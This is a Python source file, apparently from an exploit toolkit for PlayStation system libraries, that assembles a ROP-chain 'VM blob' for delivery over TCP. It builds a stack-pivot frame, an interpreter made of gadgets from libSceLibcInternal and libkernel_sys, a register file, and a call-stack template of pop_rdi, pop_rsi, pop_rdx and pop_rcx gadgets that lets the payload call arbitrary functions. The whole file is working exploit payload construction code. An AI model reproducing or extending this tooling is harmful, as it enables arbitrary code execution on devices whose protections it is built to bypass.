"""Assemble a complete VM blob ready to send over TCP.

Blob layout in memory (worker_thread=True):

  ┌─────────────────────┐  ← blob_base
  │  Pivot frame (0x40) │  pthread_create arg → LC_PIVOT reads [+0x38]
  ├─────────────────────┤
  │  Interpreter chain  │  ~10KB ROP fetch-dispatch-execute loop
  ├─────────────────────┤
  │  Register file      │  128 × 8 = 1024 bytes
  ├─────────────────────┤
  │  Scratch area       │  NUM_SCRATCH × 8 bytes (interpreter temporaries)
  ├─────────────────────┤
  │  Call stack (4KB)   │  Gadget template at top 0x100 bytes; function
  │                     │  frames grow downward. Chain 2 can relocate
  │                     │  this to an mmap'd anonymous page at runtime.
  ├─────────────────────┤
  │  Program buffer     │  N × 64 bytes (VM instructions)
  ├─────────────────────┤
  │  Data section       │  String constants, RTM buffers, etc.
  └─────────────────────┘

The caller receives the assembled bytes and a layout dict with
absolute addresses of every section, plus cs_patch_offsets for
chain 2 to relocate the call stack at runtime.
"""
import struct

from vm.interpreter import NUM_SCRATCH, InterpreterBuilder
from vm.program import INSN_SIZE, NUM_REGS, REGFILE_SIZE, Program


def _align(n, boundary=0x10):
    return (n + boundary - 1) & ~(boundary - 1)


class VmBlob:
    """Assembles the interpreter + register file + program into one blob."""

    def __init__(self, blob_base, lc_base, gadgets, pivot_offset=None,
                 lk_base=0, lk_offsets=None, worker_thread=False):
        """
        Args:
            blob_base:  absolute address where the blob will be loaded
            lc_base:    absolute address of libSceLibcInternal
            gadgets:    dict from vm.gadgets.get_vm_gadgets()
            pivot_offset: optional LC offset for the pivot gadget
            lk_base:    absolute address of libkernel_sys (for R8 JOP)
            lk_offsets: dict with 'pop_rbx_r14' and 'mov_r8_rbx_call_r14'
            worker_thread: if True, prepend a 0x40-byte pivot frame
                for pthread_create entry via LC_PIVOT.
        """
        self.blob_base = blob_base
        self.lc_base = lc_base
        self.gadgets = gadgets
        self.pivot_offset = pivot_offset
        self.lk_base = lk_base
        self.lk_offsets = lk_offsets or {}
        self.worker_thread = worker_thread

        # Layout: computed during build()
        self.interp_off = 0
        self.interp_size = 0
        self.regfile_off = 0
        self.scratch_off = 0
        self.program_off = 0
        self.data_off = 0
        self.data_buf = bytearray()

    def alloc_data(self, data):
        """Append bytes to the data section. Returns the offset within
        the data section (add self.data_addr() for absolute address)."""
        off = len(self.data_buf)
        self.data_buf += data
        while len(self.data_buf) % 8:
            self.data_buf += b'\x00'
        return off

    def data_addr(self, data_off=0):
        """Absolute address of the data section (or an offset within it)."""
        return self.blob_base + self.data_off + data_off

    def regfile_addr(self):
        return self.blob_base + self.regfile_off

    def scratch_addr(self):
        return self.blob_base + self.scratch_off

    def program_addr(self):
        return self.blob_base + self.program_off

    def interp_entry(self):
        """Absolute address of the interpreter's dispatch entry.
        This is where RSP should point to start execution."""
        return self.blob_base + self.interp_off + self._dispatch_off

    def build(self, program, reg_init=None):
        """Assemble the full blob.

        Args:
            program:   vm.Program instance (or already-built bytes)
            reg_init:  dict {reg_index: value} to pre-load into the register file

        Returns:
            (blob_bytes, layout_dict)
        """
        if isinstance(program, Program):
            prog_bytes = program.build()
        else:
            prog_bytes = bytes(program)

        prog_count = len(prog_bytes) // INSN_SIZE

        # Call stack: 4KB embedded in the blob, with the gadget template
        # in the top 0x100 bytes. Chain 2 can relocate it to an mmap'd
        # page by patching cs_patch_offsets and memcpying the template.
        CALL_STACK_SIZE = 0x1000

        # Phase 1: compute layout
        scratch_base = 0x7FFF_0000_0000
        regfile_base = 0x7FFF_0001_0000
        prog_base = 0x7FFF_0002_0000
        cs_base = 0x7FFF_0003_0000
        ib_tmp = InterpreterBuilder(
            self.blob_base, self.lc_base, self.gadgets,
            regfile_base, prog_base, scratch_base,
            lk_base=self.lk_base, lk_offsets=self.lk_offsets,
            call_stack_addr=cs_base + CALL_STACK_SIZE - 0x100)
        tmp_chain = ib_tmp.build(worker_thread=self.worker_thread)
        interp_size = _align(len(tmp_chain), 0x10)

        FRAME_SIZE = 0x40 if self.worker_thread else 0
        self.frame_size = FRAME_SIZE
        self.interp_off = FRAME_SIZE
        self.interp_size = interp_size
        self.regfile_off = self.interp_off + interp_size
        self.scratch_off = self.regfile_off + _align(REGFILE_SIZE, 0x10)
        self.call_stack_off = self.scratch_off + _align(NUM_SCRATCH * 8, 0x10)
        self.program_off = self.call_stack_off + CALL_STACK_SIZE
        self.data_off = self.program_off + _align(len(prog_bytes), 0x10)

        real_regfile = self.regfile_addr()
        real_scratch = self.scratch_addr()
        real_prog = self.program_addr()
        real_cs = self.blob_base + self.call_stack_off + CALL_STACK_SIZE - 0x100

        # Phase 2: rebuild interpreter at real addresses
        ib = InterpreterBuilder(
            self.blob_base + self.interp_off,
            self.lc_base, self.gadgets,
            real_regfile, real_prog, real_scratch,
            lk_base=self.lk_base, lk_offsets=self.lk_offsets,
            call_stack_addr=real_cs)
        interp_chain = ib.build(worker_thread=self.worker_thread)
        self._dispatch_off = ib._dispatch_off

        # Phase 3: assemble the blob
        blob = bytearray()

        if self.worker_thread:
            # Pivot frame: pthread_create arg → LC_PIVOT reads [blob+0x38]
            # [+0x38] = blob_base + 0x40 (RSP target = interpreter entry)
            frame = bytearray(0x40)
            struct.pack_into('<Q', frame, 0x38,
                             self.blob_base + 0x40)
            blob += frame

        # Interpreter chain (pad to aligned size)
        blob += interp_chain
        blob += b'\x00' * (interp_size - len(interp_chain))

        # Register file (pre-initialized)
        regfile = bytearray(REGFILE_SIZE)
        if reg_init:
            for idx, val in reg_init.items():
                if 0 <= idx < NUM_REGS:
                    struct.pack_into('<Q', regfile, idx * 8,
                                    val & 0xFFFFFFFFFFFFFFFF)
        blob += regfile
        blob += b'\x00' * (_align(REGFILE_SIZE, 0x10) - REGFILE_SIZE)

        # Scratch area (zeroed)
        scratch_size = NUM_SCRATCH * 8
        blob += b'\x00' * _align(scratch_size, 0x10)

        # Call stack area (4KB, pre-initialized with gadgets at the top)
        call_stack = bytearray(CALL_STACK_SIZE)
        # The top 0x100 bytes contain the pop sequence + return handler.
        # CS = real_cs points to call_stack_off + CALL_STACK_SIZE - 0x100.
        # Layout from CS:
        #   CS+0x00: pop_rdi gadget
        #   CS+0x08: arg1 (self-patched at runtime)
        #   CS+0x10: pop_rsi gadget
        #   CS+0x18: arg2
        #   CS+0x20: pop_rdx gadget
        #   CS+0x28: arg3
        #   CS+0x30: pop_rcx gadget
        #   CS+0x38: arg4
        #   CS+0x40: fn_addr (self-patched)
        #   CS+0x48: pop_rdi gadget  (return: eat pushed return addr or rbp)
        #   CS+0x50: 0               (dummy for pop_rdi)
        #   CS+0x58: pop_rdi gadget  (load return_frame into RDI)
        #   CS+0x60: &return_frame   (pivot target)
        #   CS+0x68: pivot gadget    (pivots RSP back to chain)
        # The return_frame is at CS+0x80: [+0x38] = post_call chain addr
        g = self.gadgets
        pop_rdi = self.lc_base + g['pop_rdi']
        pop_rsi = self.lc_base + g['pop_rsi']
        pop_rdx = self.lc_base + g['pop_rdx']
        pop_rcx = self.lc_base + g['pop_rcx']
        pivot_off = self.pivot_offset or g.get('pivot')
        if pivot_off is None:
            raise ValueError('pivot gadget offset not available')
        pivot = self.lc_base + pivot_off

        cs_local = CALL_STACK_SIZE - 0x100  # offset within call_stack buf
        # Template layout (rewritten by interpreter before each CALLCS):
        #   CS+0x00: pop_rdi   CS+0x08: arg1
        #   CS+0x10: pop_rsi   CS+0x18: arg2
        #   CS+0x20: pop_rdx   CS+0x28: arg3
        #   CS+0x30: pop_rcx   CS+0x38: arg4
        #   CS+0x40: fn_addr
        #   CS+0x48: pop_rdi   (return: eat pushed rbp)
        #   CS+0x50: 0         (dummy)
        #   CS+0x58: pop_rdi   (load return frame addr)
        #   CS+0x60: &return_frame
        #   CS+0x68: pivot
        #
        # NOTE: The called function's stack frame grows DOWN from CS+0x48,
        # overwriting CS+0x40..CS+0x00 (args + gadget addresses). The args
        # are self-patched before each call, but the gadget addresses
        # (pop_rdi, pop_rsi, pop_rdx, pop_rcx) must ALSO be restored by
        # the interpreter handler before each CALLCS. The initial values
        # here are only used on the first call.
        struct.pack_into('<Q', call_stack, cs_local + 0x00, pop_rdi)
        struct.pack_into('<Q', call_stack, cs_local + 0x10, pop_rsi)
        struct.pack_into('<Q', call_stack, cs_local + 0x20, pop_rdx)
        struct.pack_into('<Q', call_stack, cs_local + 0x30, pop_rcx)
        struct.pack_into('<Q', call_stack, cs_local + 0x48, pop_rdi)
        struct.pack_into('<Q', call_stack, cs_local + 0x50, 0)
        struct.pack_into('<Q', call_stack, cs_local + 0x58, pop_rdi)
        struct.pack_into('<Q', call_stack, cs_local + 0x60, real_cs + 0x80)
        struct.pack_into('<Q', call_stack, cs_local + 0x68, pivot)
        # Return frame at CS+0x80: [+0x38] = post_call addr (patched by interp)
        blob += call_stack

        # Program buffer
        blob += prog_bytes
        blob += b'\x00' * (_align(len(prog_bytes), 0x10) - len(prog_bytes))

        # Data section
        blob += self.data_buf
        while len(blob) % 8:
            blob += b'\x00'

        # Collect CS patch info for chain 2's mmap relocation
        cs_refs = getattr(ib, '_cs_refs', [])
        # cs_refs: [(chain_offset, cs_relative_offset), ...]
        # Each entry means: blob[interp_off + chain_offset] contains CS + cs_relative_offset.
        # Chain 2 replaces it with mmap_cs + cs_relative_offset.
        cs_patch_offsets = []
        for chain_off, cs_off in cs_refs:
            blob_off = self.interp_off + chain_off
            cs_patch_offsets.append((blob_off, cs_off))
        # Also the call_stack template itself has CS+0x80 at cs_local+0x60
        cs_template_internal_refs = [(cs_local + 0x60, 0x80)]

        layout = {
            'blob_base': self.blob_base,
            'interp_entry': self.interp_entry(),
            'regfile_addr': real_regfile,
            'scratch_addr': real_scratch,
            'program_addr': real_prog,
            'data_addr': self.data_addr(),
            'interp_size': interp_size,
            'program_insns': prog_count,
            'total_size': len(blob),
            'call_stack_off': self.call_stack_off,
            'call_stack_cs': real_cs,
            'cs_patch_offsets': cs_patch_offsets,
            'cs_template_refs': cs_template_internal_refs,
        }

        return bytes(blob), layout
